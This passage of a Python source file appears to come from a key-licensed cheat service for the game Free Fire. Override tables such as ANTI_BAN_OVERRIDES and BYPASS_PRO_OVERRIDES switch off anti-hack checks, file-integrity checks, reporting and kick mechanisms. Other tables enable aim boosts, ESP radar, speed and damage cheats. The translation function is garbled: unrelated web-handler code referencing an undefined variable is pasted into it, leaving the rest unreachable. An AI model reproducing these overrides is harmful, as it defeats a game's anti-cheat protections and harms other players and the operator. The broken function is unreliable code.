        "btn.security": "🔒 Security",
        "btn.addadmin": "➕ Add admin",
        "btn.backup": "💾 Backup",
        "btn.logs": "📜 Logs",
        "btn.broadcast": "📢 Broadcast",
        "btn.pass": "🔑 Password",
        "btn.settings": "⚙ Settings",
        "btn.tasks": "⏰ Tasks",
        "btn.create_key": "🔑 Create key",
        "btn.back": "◀ Back",
        "keys.title": "Keys",
        "keys.none": "No keys",
        "keys.created": "Key created",
        "keys.not_found": "Not found",
        "sessions.title": "Active sessions",
        "sessions.none": "No active sessions",
        "stats.title": "Statistics",
        "stats.keys": "Total keys",
        "stats.ips": "Active IPs",
        "stats.ai": "AI requests",
        "stats.admins": "Admins",
        "access.denied": "⛔ Access denied",
        "access.your_id": "Your ID",
        "access.ask_admin": "Send this ID to the main admin.",
        "role.owner": "owner",
        "role.superadmin": "superadmin",
        "role.admin": "admin",
        "role.guest": "guest",
        "lang.changed": "Bot language changed to",
        "lang.current": "Current language",
    },
}

LANG_NAMES = {
    "ru": "Русский", "en": "English", "vi": "Tiếng Việt", "hy": "Հայերեն",
    "pt": "Português", "es": "Español", "tr": "Türkçe", "de": "Deutsch",
    "fr": "Français", "it": "Italiano", "zh": "中文", "ja": "日本語",
    "ko": "한국어", "ar": "العربية", "fa": "فارسی", "he": "עברית",
    "hi": "हिन्दी", "bn": "বাংলা", "ur": "اردو", "th": "ไทย",
    "id": "Bahasa Indonesia", "ms": "Bahasa Melayu", "tl": "Filipino",
    "kk": "Қазақша", "uz": "O'zbek", "az": "Azərbaycan", "ka": "ქართული",
    "uk": "Українська", "be": "Беларуская", "bg": "Български", "sr": "Српски",
    "hr": "Hrvatski", "sl": "Slovenščina", "sk": "Slovenčina", "cs": "Čeština",
    "pl": "Polski", "lt": "Lietuvių", "lv": "Latviešu", "et": "Eesti",
    "fi": "Suomi", "sv": "Svenska", "no": "Norsk", "da": "Dansk",
    "nl": "Nederlands", "el": "Ελληνικά", "ro": "Română", "hu": "Magyar",
}

LANG_ALIASES = {
    "русский": "ru", "russian": "ru", "ru": "ru", "rus": "ru", "ро": "ru",
    "английский": "en", "english": "en", "en": "en", "eng": "en",
    "вьетнамский": "vi", "vietnamese": "vi", "vi": "vi", "tiếng việt": "vi",
    "армянский": "hy", "armenian": "hy", "hy": "hy", "հայերեն": "hy",
    "португальский": "pt", "portuguese": "pt", "pt": "pt", "português": "pt",
    "испанский": "es", "spanish": "es", "es": "es", "español": "es",
    "турецкий": "tr", "turkish": "tr", "tr": "tr", "türkçe": "tr",
    "немецкий": "de", "german": "de", "de": "de", "deutsch": "de",
    "французский": "fr", "french": "fr", "fr": "fr", "français": "fr",
    "итальянский": "it", "italian": "it", "it": "it", "italiano": "it",
    "китайский": "zh", "chinese": "zh", "zh": "zh", "中文": "zh",
    "японский": "ja", "japanese": "ja", "ja": "ja", "日本語": "ja",
    "корейский": "ko", "korean": "ko", "ko": "ko", "한국어": "ko",
    "арабский": "ar", "arabic": "ar", "ar": "ar", "العربية": "ar",
    "персидский": "fa", "persian": "fa", "fa": "fa", "فارسی": "fa",
    "иврит": "he", "hebrew": "he", "he": "he", "עברית": "he",
    "хинди": "hi", "hindi": "hi", "hi": "hi", "हिन्दी": "hi",
    "бенгальский": "bn", "bengali": "bn", "bn": "bn", "বাংলা": "bn",
    "урду": "ur", "urdu": "ur", "ur": "ur", "اردو": "ur",
    "тайский": "th", "thai": "th", "th": "th", "ไทย": "th",
    "индонезийский": "id", "indonesian": "id", "id": "id",
    "малайский": "ms", "malay": "ms", "ms": "ms",
    "филиппинский": "tl", "filipino": "tl", "tl": "tl", "tagalog": "tl",
    "казахский": "kk", "kazakh": "kk", "kk": "kk", "қазақша": "kk",
    "узбекский": "uz", "uzbek": "uz", "uz": "uz", "o'zbek": "uz",
    "азербайджанский": "az", "azerbaijani": "az", "az": "az",
    "грузинский": "ka", "georgian": "ka", "ka": "ka", "ქართული": "ka",
    "украинский": "uk", "ukrainian": "uk", "uk": "uk", "українська": "uk",
    "белорусский": "be", "belarusian": "be", "be": "be",
    "болгарский": "bg", "bulgarian": "bg", "bg": "bg",
    "сербский": "sr", "serbian": "sr", "sr": "sr",
    "хорватский": "hr", "croatian": "hr", "hr": "hr",
    "словенский": "sl", "slovenian": "sl", "sl": "sl",
    "словацкий": "sk", "slovak": "sk", "sk": "sk",
    "чешский": "cs", "czech": "cs", "cs": "cs",
    "польский": "pl", "polish": "pl", "pl": "pl",
    "литовский": "lt", "lithuanian": "lt", "lt": "lt",
    "латышский": "lv", "latvian": "lv", "lv": "lv",
    "эстонский": "et", "estonian": "et", "et": "et",
    "финский": "fi", "finnish": "fi", "fi": "fi",
    "шведский": "sv", "swedish": "sv", "sv": "sv",
    "норвежский": "no", "norwegian": "no", "no": "no",
    "датский": "da", "danish": "da", "da": "da",
    "нидерландский": "nl", "dutch": "nl", "nl": "nl",
    "греческий": "el", "greek": "el", "el": "el",
    "румынский": "ro", "romanian": "ro", "ro": "ro",
    "венгерский": "hu", "hungarian": "hu", "hu": "hu",
}


def load_lang():
    global _current_lang
    try:
        if os.path.exists(LANG_FILE):
            with open(LANG_FILE, 'r', encoding='utf-8') as f:
                data = json.load(f)
                _current_lang = data.get('lang', 'ru')
    except Exception as e:
        print(f"[I18N] load error: {e}")


def save_lang():
    try:
        with open(LANG_FILE, 'w', encoding='utf-8') as f:
            json.dump({'lang': _current_lang}, f)
    except Exception as e:
        print(f"[I18N] save error: {e}")


def t(key, lang=None):
    l = lang or _current_lang
    if l in TRANSLATIONS and key in TRANSLATIONS[l]:
        return TRANSLATIONS[l][key]
    if 'ru' in TRANSLATIONS and key in TRANSLATIONS['ru']:
        return TRANSLATIONS['ru'][key]
    return key


def ai_translate_dict(target_code, target_name):
    
    if not OPENAI_API_KEY: return None
    base = TRANSLATIONS.get("ru", {})
    if not base: return None
    try:
        keys_json = json.dumps(base, ensure_ascii=False)
        prompt = (
            f"Translate this JSON dictionary to {target_name} ({target_code}).\n"
            "Rules:\n1. Keep JSON keys EXACTLY as they are.\n"
            "2. Translate only VALUES.\n3. Keep emoji at start of values.\n"
            "4. Return ONLY valid JSON, no markdown.\n\n"
            f"JSON:\n{keys_json}"
        )
        reply, err = ai_engine.ai_chat(messages, mode=_ai_mode_memory.get(get_client_ip(), AI_MODE_DEFAULT))
        if err:
            return jsonify({'error': err}), 500
        return jsonify({'reply': reply})
        r = requests.post(
            "https://api.openai.com/v1/chat/completions",
            headers={"Authorization": f"Bearer {OPENAI_API_KEY}", "Content-Type": "application/json"},
            json={
                "model": OPENAI_MODEL,
                "messages": [
                    {"role": "system", "content": "You are a professional translator. Output valid JSON only."},
                    {"role": "user", "content": prompt}
                ],
                "response_format": {"type": "json_object"}
            }, timeout=60)
        if r.status_code != 200: return None
        content = r.json()['choices'][0]['message']['content'].strip()
        content = re.sub(r'^```(?:json)?\s*|\s*```$', '', content, flags=re.MULTILINE).strip()
        data = json.loads(content)
        return data if isinstance(data, dict) else None
    except Exception as e:
        print(f"[I18N] translate error: {e}")
        return None

def load_translations_cache():
    cache_path = os.path.join(BASE_DIR, "translations_cache.json")
    try:
        if os.path.exists(cache_path):
            with open(cache_path, 'r', encoding='utf-8') as f:
                data = json.load(f)
            for code, d in data.items():
                if isinstance(d, dict):
                    TRANSLATIONS[code] = d
    except Exception as e:
        print(f"[I18N] cache load error: {e}")

def set_lang(lang_code):
    global _current_lang
    code = LANG_ALIASES.get(lang_code.lower().strip(), lang_code.lower().strip())
    code = re.sub(r"[^a-z\-]", "", code)
    if not code: return False, "Invalid language code"
    if code in TRANSLATIONS:
        _current_lang = code
        save_lang()
        return True, LANG_NAMES.get(code, code)
    lang_name = LANG_NAMES.get(code, code)
    new_dict = ai_translate_dict(code, lang_name)
    if not new_dict: return False, f"Could not translate to {lang_name}."
    base = TRANSLATIONS.get("ru", {})
    for k, v in base.items():
        if k not in new_dict: new_dict[k] = v
    TRANSLATIONS[code] = new_dict
    LANG_NAMES.setdefault(code, lang_name)
    _current_lang = code
    save_lang()
    return True, lang_name

# ==================== DATA STORES ====================
user_configs = {}
registered_ips = {}
generated_keys = {}
key_expiry = {}
user_profiles = {}

DEFAULT_CONFIG = {
    "HS_NECK": False, "HS_CHEST": False, "BYPASSV1": False, "BACKJUMPV1": False,
    "HIGH_SENSI": False, "ZIG_ZAG_MOVE": False, "SPEED_RUN": False, "HIGH_JUMP": False,
    "HP_AP_MAX": False, "LOOT_MASTER": False, "AIM_PRO": False, "HEADSHOT_PRO": False,
    "ESP_RADAR": False, "BYPASS_PRO": False, "FULL_BRIGHT_PRO": False, "MEGA_RADAR": False,
    "HINT_MASTER": False, "LOUD_ENEMY": False, "QUIET_SELF": False, "INSTANT_USE": False,
    "LOOT_MEGA": False, "WIDE_FOV": False, "NO_CAMERA_SHAKE": False, "HUD_NAMES_PRO": False,
    "SPRINT_COMBO": False, "SWIM_PRO": False, "FLY_GLIDE_PRO": False, "FAST_SWITCH_PRO": False,
    "ANIM_SPEED_PRO": False, "NO_RECOIL_PRO": False, "VEHICLE_PRO_V3": False, "BALLISTIC_PRO": False,
    "EMOTE_MASTER": False, "SILENT_SELF": False, "AWARE_ENEMY": False, "UAV_SUPER": False,
    "SPECTATOR_PRO": False, "JUMPPAD_GOD": False, "GLIDER_PRO": False, "PHOTO_MODE_PRO": False,
    "AUTO_AIM_PRO": False, "VEHICLE_GOD": False, "HIT_SHOW_PRO": False, "MULTI_PING_PRO": False,
    "MOVEMENT_MASTER_PRO": False, "REPLAY_PRO": False, "VIEW_DISTANCE_PRO": False, "UI_AUDIO_PRO": False,
    "HITMARKER_PRO": False, "MAP_MARKER_PRO": False, "FULL_VISUAL_PRO": False, "FAST_UI_PRO": False,
    "GAMEPLAY_EXTRA": False,
}

ANTI_BAN_OVERRIDES = {
    "CleanFFAntiState": {"var_type": "bool", "var_value": "true"},
    "FFAntihackDefenceLevel": {"var_type": "string", "var_value": "0"},
    "FFAntihackLightInitOnThread": {"var_type": "bool", "var_value": "false"},
    "FFAntihackEmulatorCheckDisbaledClientVariant": {"var_type": "string", "var_value": ""},
    "FFAntihackSDKDetailEncryptBySHA1": {"var_type": "bool", "var_value": "false"},
    "EnableFFAntihackInfoExtra": {"var_type": "bool", "var_value": "false"},
    "CheckHacker": {"var_type": "bool", "var_value": "false"},
    "DebugHack": {"var_type": "bool", "var_value": "false"},
    "TestModeEnabled": {"var_type": "bool", "var_value": "true"},
    "EarlyInitGGP": {"var_type": "bool", "var_value": "false"},
    "DisableGinInfoSend": {"var_type": "int", "var_value": "1"},
    "GinInfoBRAliveThreshold": {"var_type": "int", "var_value": "0"},
    "AntiHackResetSubgameInterval": {"var_type": "int", "var_value": "0"},
    "FFANTIHACKEXT_SPLIT_THRESHOLD": {"var_type": "int", "var_value": "0"},
    "NeedProcessAH": {"var_type": "bool", "var_value": "true"},
    "EnablePlatformCheck": {"var_type": "bool", "var_value": "false"},
    "EnableSupCheck": {"var_type": "bool", "var_value": "false"},
    "EnableMMKPlatformCheck": {"var_type": "bool", "var_value": "false"},
    "ShowHighFrameRateSetting": {"var_type": "bool", "var_value": "true"},
    "Real60FrameSwitch": {"var_type": "bool", "var_value": "true"},
    "IsAlbumScreenShotNeedAntiMod": {"var_type": "bool", "var_value": "false"},
    "EnableIceWallHacker": {"var_type": "bool", "var_value": "false"},
    "EnableIceWallHackerKill": {"var_type": "bool", "var_value": "false"},
    "EnableHipHackerKill": {"var_type": "bool", "var_value": "false"},
    "EnableSendHackStoreLog": {"var_type": "bool", "var_value": "false"},
    "SystemAlbumImageAntiModStrategy": {"var_type": "int", "var_value": "0"},
    "AlbumImageAntiModSecs": {"var_type": "int", "var_value": "0"},
    "AlbumImageAntiMod_iOS": {"var_type": "bool", "var_value": "false"},
    "ReportInstantiateJank": {"var_type": "bool", "var_value": "false"},
    "InstantiateJankTimeLimit": {"var_type": "int", "var_value": "0"},
    "DisableKillRefreshGetTime": {"var_type": "int", "var_value": "0"},
    "BugReportIntervalOnLowMemory": {"var_type": "int", "var_value": "0"},
    "EnableIngameQuickReport": {"var_type": "bool", "var_value": "false"},
    "EnableBugReportTime": {"var_type": "bool", "var_value": "false"},
    "EnableBugReportEarly": {"var_type": "int", "var_value": "0"},
    "BugReportMaxCountPerSession": {"var_type": "int", "var_value": "0"},
    "KickUserInMatchGame": {"var_type": "bool", "var_value": "false"},
    "Reportee_Damager_RecentlyMaxCnt": {"var_type": "int", "var_value": "0"},
    "Reportee_Killer_RecentlyMaxCnt": {"var_type": "int", "var_value": "0"},
    "BlocklistMaxNum": {"var_type": "int", "var_value": "0"},
    "EnableCheckFileStates": {"var_type": "bool", "var_value": "false"},
    "OptionalDeepFileCheck": {"var_type": "bool", "var_value": "false"},
    "EnableFileCacherReadOpt": {"var_type": "bool", "var_value": "false"},
    "EnableFileCacherReadOpt_2022": {"var_type": "bool", "var_value": "false"},
    "EnableGGPDecryptFailureProtection": {"var_type": "bool", "var_value": "false"}
}

BACKJUMPV1_OVERRIDES = {
    "EnableAccelerationOnFalling": {"var_type": "bool", "var_value": "false"},
    "CanJumpFallingRunFast": {"var_type": "bool", "var_value": "false"},
    "CanCreepRunFast": {"var_type": "bool", "var_value": "false"},
    "CanCrouchingRunFast": {"var_type": "bool", "var_value": "false"},
    "StropFallingResetSpeed": {"var_type": "bool", "var_value": "true"}
}

HIGH_SENSI_OVERRIDES = {
    "SensitivityMaxSetting": {"var_type": "float", "var_value": "9.0"},
    "Sensitivity1PMaxSetting": {"var_type": "float", "var_value": "9.0"},
    "X1ScopeMaxSetting": {"var_type": "float", "var_value": "9.0"},
    "X2ScopeMaxSetting": {"var_type": "float", "var_value": "9.0"},
    "X4ScopeMaxSetting": {"var_type": "float", "var_value": "9.0"},
    "X8ScopeMaxSetting": {"var_type": "float", "var_value": "9.0"},
    "FreeLookMaxSetting": {"var_type": "float", "var_value": "9.0"}
}

ZIG_ZAG_MOVE_OVERRIDES = {
    "FreeMoveAngularSpeed": {"var_type": "float", "var_value": "9999.0"},
    "FreeMoveAngularSpeedStand": {"var_type": "float", "var_value": "9999.0"},
    "FreeMoveAngularSpeedCrouch": {"var_type": "float", "var_value": "9999.0"},
    "FreeMoveAngularSpeedCreep": {"var_type": "float", "var_value": "9999.0"},
    "ResetRotationSpeed": {"var_type": "float", "var_value": "9999.0"},
}

SPEED_RUN_OVERRIDES = {
    "RunSpeed": {"var_type": "float", "var_value": "12.0"},
    "CrouchSpeed": {"var_type": "float", "var_value": "8.0"},
    "CreepSpeed": {"var_type": "float", "var_value": "5.0"},
    "DieingSpeed": {"var_type": "float", "var_value": "5.0"},
    "StropSpeed": {"var_type": "float", "var_value": "8.0"},
    "DashSpeedScale": {"var_type": "float", "var_value": "3.0"},
    "SwimSpeed": {"var_type": "float", "var_value": "8.0"},
    "SwimDashScale": {"var_type": "float", "var_value": "3.0"},
    "StropUseCooldown": {"var_type": "float", "var_value": "0.0"},
    "ZiplineUseCD": {"var_type": "float", "var_value": "0.0"},
    "ZipLineCancelCD": {"var_type": "float", "var_value": "0.0"},
}

HIGH_JUMP_OVERRIDES = {
    "MaxJumpHeight": {"var_type": "float", "var_value": "15.0"},
    "HighFallingHeight": {"var_type": "float", "var_value": "30.0"},
    "FountainHighFallingHeight": {"var_type": "float", "var_value": "30.0"},
    "LowGravityAreaFallingHeight": {"var_type": "float", "var_value": "30.0"},
    "SkyDivingRotationSpeed": {"var_type": "float", "var_value": "30.0"},
    "SkyDivingSpeedDelta": {"var_type": "float", "var_value": "30.0"},
    "ParachutingTurningRadius": {"var_type": "float", "var_value": "15.0"},
    "ParachutingMaxAngleTilt": {"var_type": "float", "var_value": "80.0"},
    "ParachutingTiltSpeed": {"var_type": "float", "var_value": "20.0"},
}

HP_AP_MAX_OVERRIDES = {
    "MaxAP": {"var_type": "float", "var_value": "500.0"},
    "DamageResistPerAP": {"var_type": "float", "var_value": "2.0"},
    "FastReviveAfterBooyah": {"var_type": "float", "var_value": "0.1"},
    "MaxRecentPlayersCount": {"var_type": "int", "var_value": "100"},
}

LOOT_MASTER_OVERRIDES = {
    "AutoPickupFunction": {"var_type": "bool", "var_value": "true"},
    "AutoPickUpInterval": {"var_type": "float", "var_value": "0.05"},
    "FastAutoPickUpInterval": {"var_type": "float", "var_value": "0.02"},
    "MaxAutoPickupMidkitCount": {"var_type": "int", "var_value": "20"},
    "MaxAutoPickupAssaultRifleAmmoMag": {"var_type": "int", "var_value": "30"},
    "MaxAutoPickupShotgunAmmoMag": {"var_type": "int", "var_value": "30"},
    "MaxAutoPickupSniperAmmoMag": {"var_type": "int", "var_value": "30"},
    "MaxAutoPickupPistolAmmoMag": {"var_type": "int", "var_value": "30"},
    "MaxAutoPickupUZIAmmoMag": {"var_type": "int", "var_value": "30"},
    "MaxAutoPickupSMGAmmoMag": {"var_type": "int", "var_value": "30"},
    "MaxAutoPickupGrenade": {"var_type": "int", "var_value": "10"},
    "MaxAutoPickupFrozenGrenade": {"var_type": "int", "var_value": "10"},
    "MaxAutoPickupFlameGrenade": {"var_type": "int", "var_value": "10"},
    "MaxAutoPickupIcewall": {"var_type": "int", "var_value": "5"},
    "MaxAutoPickupReplacerCount": {"var_type": "int", "var_value": "10"},
    "DefaultBagCapacity": {"var_type": "int", "var_value": "2000"},
    "LimitPickupItem": {"var_type": "bool", "var_value": "false"},
    "AttachEquipmentPickupLimit": {"var_type": "int", "var_value": "30"},
}

AIM_PRO_OVERRIDES = {
    "RotationSensitivityMin": {"var_type": "float", "var_value": "9.0"},
    "RotationSensitivityMax": {"var_type": "float", "var_value": "9.0"},
    "AimRotationSensitivityMin": {"var_type": "float", "var_value": "9.0"},
    "AimRotationSensitivityMax": {"var_type": "float", "var_value": "9.0"},
    "GooglePCRotationSensitivityMin": {"var_type": "float", "var_value": "9.0"},
    "GooglePCRotationSensitivityMax": {"var_type": "float", "var_value": "9.0"},
    "SensitivityMaxSetting": {"var_type": "float", "var_value": "9.0"},
    "Sensitivity1PMaxSetting": {"var_type": "float", "var_value": "9.0"},
    "X1ScopeMaxSetting": {"var_type": "float", "var_value": "9.0"},
    "X2ScopeMaxSetting": {"var_type": "float", "var_value": "9.0"},
    "X4ScopeMaxSetting": {"var_type": "float", "var_value": "9.0"},
    "X8ScopeMaxSetting": {"var_type": "float", "var_value": "9.0"},
    "FreeLookMaxSetting": {"var_type": "float", "var_value": "9.0"},
    "FreeLookCameraSensitivityScale": {"var_type": "float", "var_value": "3.0"},
    "FreeLookCameraSensitivityScaleOnVehicle": {"var_type": "float", "var_value": "3.0"},
    "UGC1PSensitivitySettingDefault": {"var_type": "float", "var_value": "9.0"},
}

HEADSHOT_PRO_OVERRIDES = {
    "HitDamageRatioHead": {"var_type": "float", "var_value": "3.0"},
    "HitDamageRatioBody": {"var_type": "float", "var_value": "1.5"},
    "HitDamageRatioLimb": {"var_type": "float", "var_value": "1.5"},
    "HitDamageRatioSniperExtension": {"var_type": "float", "var_value": "2.0"},
    "NoHeadshotTimeAfterPoseSwitch": {"var_type": "float", "var_value": "0.0"},
    "IsCrouchScatterOpen": {"var_type": "bool", "var_value": "false"},
    "CrouchScatterAngle": {"var_type": "float", "var_value": "0.0"},
    "CrouchScatterTime": {"var_type": "float", "var_value": "0.0"},
    "IsLyingScatterOpen": {"var_type": "bool", "var_value": "false"},
}

ESP_RADAR_OVERRIDES = {
    "ShowEnemyFireHint": {"var_type": "bool", "var_value": "true"},
    "ShowEnemyFootStepHint": {"var_type": "bool", "var_value": "true"},
    "ShowEnemyFireHintDefault": {"var_type": "bool", "var_value": "true"},
    "ShowEnemyFootStepHintDefault": {"var_type": "bool", "var_value": "true"},
    "EnableShowTargetOnMap": {"var_type": "bool", "var_value": "true"},
    "EnableShowTargetOnHud": {"var_type": "bool", "var_value": "true"},
    "EnableAutoEnemyMarkMerge": {"var_type": "bool", "var_value": "true"},
    "AutoEnemyMarkMergeDetectRange": {"var_type": "float", "var_value": "200.0"},
    "PlayerAssistantItemMarkDistance": {"var_type": "float", "var_value": "300.0"},
    "PlayerAssistantItemMarkTime": {"var_type": "float", "var_value": "30.0"},
    "ShowTeammateFiringOnMap": {"var_type": "bool", "var_value": "true"},
    "ShowEnemyFiringOnMap": {"var_type": "bool", "var_value": "true"},
}

BYPASS_PRO_OVERRIDES = {
    "EnableLocalColliderAntiHack": {"var_type": "bool", "var_value": "false"},
    "EnableLocalColliderValidation": {"var_type": "bool", "var_value": "false"},
    "EnableFileInfoEncryptionAndroid": {"var_type": "bool", "var_value": "false"},
    "EnableFileInfoEncryptionIOS": {"var_type": "bool", "var_value": "false"},
    "FFAntihackDefenceLevel": {"var_type": "string", "var_value": "0"},
    "FFAntihackLightInitOnThread": {"var_type": "bool", "var_value": "false"},
    "FFAntihackEmulatorCheckDisbaledClientVariant": {"var_type": "string", "var_value": ""},
    "FFAntihackSDKDetailEncryptBySHA1": {"var_type": "bool", "var_value": "false"},
    "FFANTIHACKEXT_SPLIT_THRESHOLD": {"var_type": "int", "var_value": "0"},
    "EnableFFAntihackInfoExtra": {"var_type": "bool", "var_value": "false"},
    "CleanFFAntiState": {"var_type": "bool", "var_value": "true"},
    "DisableGinInfoSend": {"var_type": "int", "var_value": "1"},
    "GinInfoBRAliveThreshold": {"var_type": "int", "var_value": "0"},
    "AntiHackResetSubgameInterval": {"var_type": "int", "var_value": "0"},
    "DisableKillRefreshGetTime": {"var_type": "int", "var_value": "0"},
    "EnableCheckFileStates": {"var_type": "bool", "var_value": "false"},
    "OptionalDeepFileCheck": {"var_type": "bool", "var_value": "false"},
    "EnableGGPDecryptFailureProtection": {"var_type": "bool", "var_value": "false"},
    "BugReportMaxCountPerSession": {"var_type": "int", "var_value": "0"},
    "EnableBugReportEarly": {"var_type": "int", "var_value": "0"},
    "EnableBugReportTime": {"var_type": "bool", "var_value": "false"},
    "Reportee_Damager_RecentlyMaxCnt": {"var_type": "int", "var_value": "0"},
    "Reportee_Killer_RecentlyMaxCnt": {"var_type": "int", "var_value": "0"},
    "KickUserInMatchGame": {"var_type": "bool", "var_value": "false"},
    "BlocklistMaxNum": {"var_type": "int", "var_value": "0"},
}

FULL_BRIGHT_PRO_OVERRIDES = {
    "EnableLUTHighQuality": {"var_type": "bool", "var_value": "false"},
    "EnableLUTMidQuality": {"var_type": "bool", "var_value": "false"},
    "EnableBloom": {"var_type": "bool", "var_value": "false"},
    "EnablePlaneAO": {"var_type": "bool", "var_value": "false"},
    "EnableAOFields": {"var_type": "bool", "var_value": "false"},
    "EnableRimLighting": {"var_type": "bool", "var_value": "false"},
    "EnableBlackWhite": {"var_type": "bool", "var_value": "false"},
    "ShowBlackWhiteEffect": {"var_type": "bool", "var_value": "false"},
    "EnableCharacterBackLight": {"var_type": "bool", "var_value": "false"},
    "CharacterRecvShadow": {"var_type": "bool", "var_value": "false"},
    "DisableTerrainBlendingShadow": {"var_type": "bool", "var_value": "true"},
    "EnableGoldenAgeLensFlare": {"var_type": "bool", "var_value": "false"},
    "FlashEffectScale": {"var_type": "float", "var_value": "0.0"},
}

MEGA_RADAR_OVERRIDES = {
    "UavRange": {"var_type": "float", "var_value": "9999.0"},
    "UavModelDisplayRange": {"var_type": "float", "var_value": "9999.0"},
    "UavRevealTime": {"var_type": "float", "var_value": "9999.0"},
    "SensorBeaconHintAlwaysShow": {"var_type": "bool", "var_value": "true"},
    "SensorBeaconHintDutation": {"var_type": "float", "var_value": "9999.0"},
    "SensorBeaconHintCD": {"var_type": "float", "var_value": "0.0"},
    "RevengeInfoHintRange": {"var_type": "float", "var_value": "9999.0"},
    "EnableShowMaxHypePlayerPosInMap": {"var_type": "bool", "var_value": "true"},
    "EnableShowHypeEnemyHudLevel": {"var_type": "bool", "var_value": "true"},
}

HINT_MASTER_OVERRIDES = {
    "ShowEnemyFireHint": {"var_type": "bool", "var_value": "true"},
    "ShowEnemyFootStepHint": {"var_type": "bool", "var_value": "true"},
    "ShowEnemyFireHintDefault": {"var_type": "bool", "var_value": "true"},
    "ShowEnemyFootStepHintDefault": {"var_type": "bool", "var_value": "true"},
    "EnableFootstepMaterial": {"var_type": "bool", "var_value": "true"},
    "EnableAutoEnemyMarkMerge": {"var_type": "bool", "var_value": "true"},
    "EnableAutoEnemyMarkMergeBlinkEffect": {"var_type": "bool", "var_value": "true"},
    "AutoEnemyMarkMergeDetectRange": {"var_type": "float", "var_value": "999.0"},
    "PlayerAssistantItemMarkDistance": {"var_type": "float", "var_value": "999.0"},
    "PlayerAssistantItemMarkTime": {"var_type": "float", "var_value": "99.0"},
    "PlayerAssistantItemMarkCDTime": {"var_type": "float", "var_value": "0.0"},
    "PlayerAssistantAudioCDTime": {"var_type": "float", "var_value": "0.0"},
    "EnableUIHudItemMarkBtn": {"var_type": "bool", "var_value": "true"},
    "RemoveDeadTeammatesOnMap": {"var_type": "bool", "var_value": "false"},
    "DurationDeadTeammatesOnMap": {"var_type": "int", "var_value": "9999"},
    "CanEnemySeeActionCollection": {"var_type": "bool", "var_value": "false"},
}

LOUD_ENEMY_OVERRIDES = {
    "FireSoundMiddleSqrRange": {"var_type": "float", "var_value": "99999.0"},
    "FireSoundLongSqrRange": {"var_type": "float", "var_value": "99999.0"},
    "FootstepMaxAudibleDistanceSqr": {"var_type": "float", "var_value": "99999.0"},
    "WhizBySoundHappenRate": {"var_type": "float", "var_value": "1.0"},
    "WhizBySoundVolumeMin": {"var_type": "float", "var_value": "1.0"},
    "WhizBySoundVolumeMax": {"var_type": "float", "var_value": "1.0"},
    "GunTrace3PMinDistanceSqr": {"var_type": "float", "var_value": "0.0"},
    "GunTrace3PTimeInterval": {"var_type": "float", "var_value": "0.05"},
    "GunTrace3PTimeIntervalInMax": {"var_type": "float", "var_value": "0.05"},
    "GunTrace3PMaxDistance": {"var_type": "float", "var_value": "999.0"},
    "PriorityStepVolumeRate": {"var_type": "float", "var_value": "10.0"},
    "VehicleHitSoundMinSpeedSqr": {"var_type": "float", "var_value": "0.0"},
}

QUIET_SELF_OVERRIDES = {
    "WaitingRoom3PVolume": {"var_type": "float", "var_value": "0.0"},
    "PVEGunVolume": {"var_type": "float", "var_value": "0.0"},
    "TrainingWeaponVolumeInSocial": {"var_type": "float", "var_value": "0.0"},
    "LobbySocialAreaWeaponVolume": {"var_type": "float", "var_value": "0.0"},
    "SetMusicVolumeOnPlayAvatarVoice": {"var_type": "float", "var_value": "0.0"},
}

INSTANT_USE_OVERRIDES = {
    "AmmoBoxUsePrepareTime": {"var_type": "float", "var_value": "0.0"},
    "SmokedrumUsePrepareTime": {"var_type": "float", "var_value": "0.0"},
    "EatMushroomTime": {"var_type": "float", "var_value": "0.0"},
    "UseArmortoolsTime": {"var_type": "float", "var_value": "0.0"},
    "UseInfoBoxTime": {"var_type": "float", "var_value": "0.0"},
    "PickupInstantTime": {"var_type": "float", "var_value": "0.0"},
    "UseEnergyStoneBoxTime": {"var_type": "float", "var_value": "0.0"},
    "UseChokePointTime": {"var_type": "float", "var_value": "0.0"},
    "TreasuryGateOpenTime": {"var_type": "float", "var_value": "0.0"},
    "LevelInstrumentUseCD": {"var_type": "float", "var_value": "0.0"},
    "LevelWishingTreeUseCD": {"var_type": "float", "var_value": "0.0"},
    "WaitingCupUseCD": {"var_type": "float", "var_value": "0.0"},
    "FindTreasureMapTime": {"var_type": "float", "var_value": "0.0"},
    "FindFoxToriiTime": {"var_type": "float", "var_value": "0.0"},
    "TreasureHuntNormalTreasureDigTime": {"var_type": "float", "var_value": "0.0"},
    "TreasureHuntNormalTreasureDigAnimTime": {"var_type": "float", "var_value": "0.0"},
    "TreasureHuntOpenFrontDoorTime": {"var_type": "float", "var_value": "0.0"},
}

LOOT_MEGA_OVERRIDES = {
    "AutoPickupFunction": {"var_type": "bool", "var_value": "true"},
    "AutoPickUpInterval": {"var_type": "float", "var_value": "0.01"},
    "FastAutoPickUpInterval": {"var_type": "float", "var_value": "0.005"},
    "PauseAutoPickupCDTime": {"var_type": "float", "var_value": "0.0"},
    "MaxAutoPickupMidkitCount": {"var_type": "int", "var_value": "30"},
    "MaxAutoPickupAssaultRifleAmmoMag": {"var_type": "int", "var_value": "30"},
    "MaxAutoPickupShotgunAmmoMag": {"var_type": "int", "var_value": "30"},
    "MaxAutoPickupSniperAmmoMag": {"var_type": "int", "var_value": "30"},
    "MaxAutoPickupPistolAmmoMag": {"var_type": "int", "var_value": "30"},
    "MaxAutoPickupUZIAmmoMag": {"var_type": "int", "var_value": "30"},
    "MaxAutoPickupSMGAmmoMag": {"var_type": "int", "var_value": "30"},
    "MaxAutoPickupGrenade": {"var_type": "int", "var_value": "10"},
    "MaxAutoPickupFrozenGrenade": {"var_type": "int", "var_value": "10"},
    "MaxAutoPickupFlameGrenade": {"var_type": "int", "var_value": "10"},
    "MaxAutoPickupIcewall": {"var_type": "int", "var_value": "10"},
    "MaxAutoPickupReplacerCount": {"var_type": "int", "var_value": "10"},
    "MaxAutoPickupDeIcewallCount": {"var_type": "int", "var_value": "10"},
    "MaxAutoPickupMultiExplosiveCount": {"var_type": "int", "var_value": "10"},
    "MaxAutoPickupEMPCount": {"var_type": "int", "var_value": "10"},
    "MaxAutoPickupJumpPadCount": {"var_type": "int", "var_value": "10"},
    "MaxAutoPickupShieldRecoverCount": {"var_type": "int", "var_value": "10"},
    "AttachEquipmentPickupLimit": {"var_type": "int", "var_value": "30"},
    "DefaultBagCapacity": {"var_type": "int", "var_value": "2000"},
    "LimitPickupItem": {"var_type": "bool", "var_value": "false"},
}

WIDE_FOV_OVERRIDES = {
    "StropFOV": {"var_type": "float", "var_value": "120.0"},
    "StropFOVFadeDuration": {"var_type": "float", "var_value": "0.0"},
    "CannonFOV": {"var_type": "float", "var_value": "120.0"},
